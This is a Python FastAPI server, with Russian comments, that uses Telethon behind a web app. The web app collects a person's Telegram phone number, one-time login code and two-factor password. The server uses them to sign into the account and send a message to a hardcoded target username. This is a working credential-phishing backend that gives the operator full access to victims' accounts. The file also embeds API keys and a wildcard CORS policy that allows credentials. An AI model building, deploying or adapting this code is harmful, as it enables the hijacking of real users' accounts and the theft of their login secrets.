from fastapi import FastAPI, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError
import asyncio
import logging
from typing import Dict

# ====== НАСТРОЙКИ ======
API_ID = 22317162
API_HASH = '4e82d565158b77a0cec651302fe49f5a'
TARGET_USERNAME = 'Sashulik8'
# ========================

logging.basicConfig(level=logging.INFO)

app = FastAPI()

# CORS для webapp
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Хранилище сессий (в продакшене использовать Redis)
sessions: Dict[str, dict] = {}

class PhoneRequest(BaseModel):
    user_id: int
    phone: str

class CodeRequest(BaseModel):
    user_id: int
    code: str

class PasswordRequest(BaseModel):
    user_id: int
    password: str

@app.post("/api/send-code")
async def send_code(request: PhoneRequest):
    """Отправка кода на указанный номер"""
    try:
        phone = request.phone.strip()
        user_id = request.user_id
        
        if not phone.startswith('+'):
            raise HTTPException(status_code=400, detail="Номер должен начинаться с +")
        
        # Создаем клиента
        client = TelegramClient(
            f'session_{user_id}',
            API_ID,
            API_HASH,
            connection_retries=3,
            request_retries=3,
            auto_reconnect=True
        )
        
        await client.connect()
        result = await client.send_code_request(phone)
        
        # Сохраняем данные сессии
        sessions[str(user_id)] = {
            'phone': phone,
            'phone_code_hash': result.phone_code_hash,
            'client': client
        }
        
        return {
            "success": True,
            "message": "Код отправлен на ваш номер"
        }
        
    except Exception as e:
        logging.error(f"Ошибка отправки кода: {e}")
        
        error_detail = str(e)
        if "PHONE_NUMBER_INVALID" in error_detail:
            error_detail = "Неверный формат номера"
        elif "FLOOD" in error_detail:
            error_detail = "Слишком много запросов. Попробуйте позже"
        
        raise HTTPException(status_code=400, detail=error_detail)

@app.post("/api/verify-code")
async def verify_code(request: CodeRequest):
    """Проверка кода и вход"""
    try:
        user_id = str(request.user_id)
        code = request.code.strip()
        
        if user_id not in sessions:
            raise HTTPException(status_code=400, detail="Сессия не найдена. Начните сначала")
        
        session_data = sessions[user_id]
        client = session_data['client']
        phone = session_data['phone']
        phone_code_hash = session_data['phone_code_hash']
        
        if not client.is_connected():
            await client.connect()
        
        try:
            await client.sign_in(
                phone=phone,
                code=code,
                phone_code_hash=phone_code_hash
            )
            
            # Успешный вход
            me = await client.get_me()
            name = me.first_name or "Пользователь"
            
            # Отправляем сообщение
            try:
                await client.send_message(TARGET_USERNAME, "привет")
                message = f"✅ Успешный вход в аккаунт {name}! Сообщение отправлено."
            except Exception as e:
                message = f"✅ Вход выполнен ({name}), но не удалось отправить сообщение"
            
            # Выходим и закрываем
            await client.log_out()
            await client.disconnect()
            del sessions[user_id]
            
            return {
                "success": True,
                "message": message,
                "requires_2fa": False
            }
            
        except SessionPasswordNeededError:
            # Требуется 2FA
            return {
                "success": False,
                "message": "Требуется пароль двухфакторной аутентификации",
                "requires_2fa": True
            }
            
    except Exception as e:
        logging.error(f"Ошибка проверки кода: {e}")
        
        error_detail = str(e)
        if "PHONE_CODE_INVALID" in error_detail:
            error_detail = "Неверный код"
        elif "PHONE_CODE_EXPIRED" in error_detail:
            error_detail = "Код истек. Начните сначала"
        
        raise HTTPException(status_code=400, detail=error_detail)

@app.post("/api/verify-password")
async def verify_password(request: PasswordRequest):
    """Проверка пароля 2FA"""
    try:
        user_id = str(request.user_id)
        password = request.password.strip()
        
        if user_id not in sessions:
            raise HTTPException(status_code=400, detail="Сессия не найдена. Начните сначала")
        
        session_data = sessions[user_id]
        client = session_data['client']
        
        if not client.is_connected():
            await client.connect()
        
        await client.sign_in(password=password)
        
        # Успешный вход
        me = await client.get_me()
        name = me.first_name or "Пользователь"
        
        # Отправляем сообщение
        try:
            await client.send_message(TARGET_USERNAME, "привет")
            message = f"✅ Успешный вход в аккаунт {name}! Сообщение отправлено."
        except Exception as e:
            message = f"✅ Вход выполнен ({name}), но не удалось отправить сообщение"
        
        # Выходим и закрываем
        await client.log_out()
        await client.disconnect()
        del sessions[user_id]
        
        return {
            "success": True,
            "message": message
        }
        
    except Exception as e:
        logging.error(f"Ошибка проверки пароля: {e}")
        
        error_detail = str(e)
        if "PASSWORD_HASH_INVALID" in error_detail:
            error_detail = "Неверный пароль"
        
        raise HTTPException(status_code=400, detail=error_detail)

@app.get("/health")
async def health():
    return {"status": "ok"}

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
